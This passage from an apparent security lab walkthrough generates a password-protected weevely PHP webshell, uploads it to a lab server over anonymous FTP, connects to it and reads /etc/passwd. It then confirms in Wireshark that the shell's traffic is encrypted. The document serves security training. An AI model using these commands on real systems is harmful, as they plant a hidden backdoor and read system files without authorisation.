* Create a php agent: `weevely generate passwordhere ~/backddd.php`
* This creates a password protected webshell that can be uploaded to the target server
* Upload the php agent to the target server: `ftp-upload -h 10.0.5.25 -u anonymous --password 123 -d /upload/ backddd.php`
* Connect to the php agent: `weevely http://10.0.5.25/upload/backddd.php passwordhere`

Test Weevely Agent Encryption

* Start a wireshark capture on `wg0` interface with a capture filter of `port 80`
* When connected to the agent: `cat /etc/passwd`
* Check wireshark, select a packet, select Analyze, Follow, TCP Stream
* You can see that the contents for /etc/passwd are encrypted in the wireshark capture. Earlier in the lab you saw that web shells like simplebackdoor.php were unencrypted and fully readable in the wireshark capture.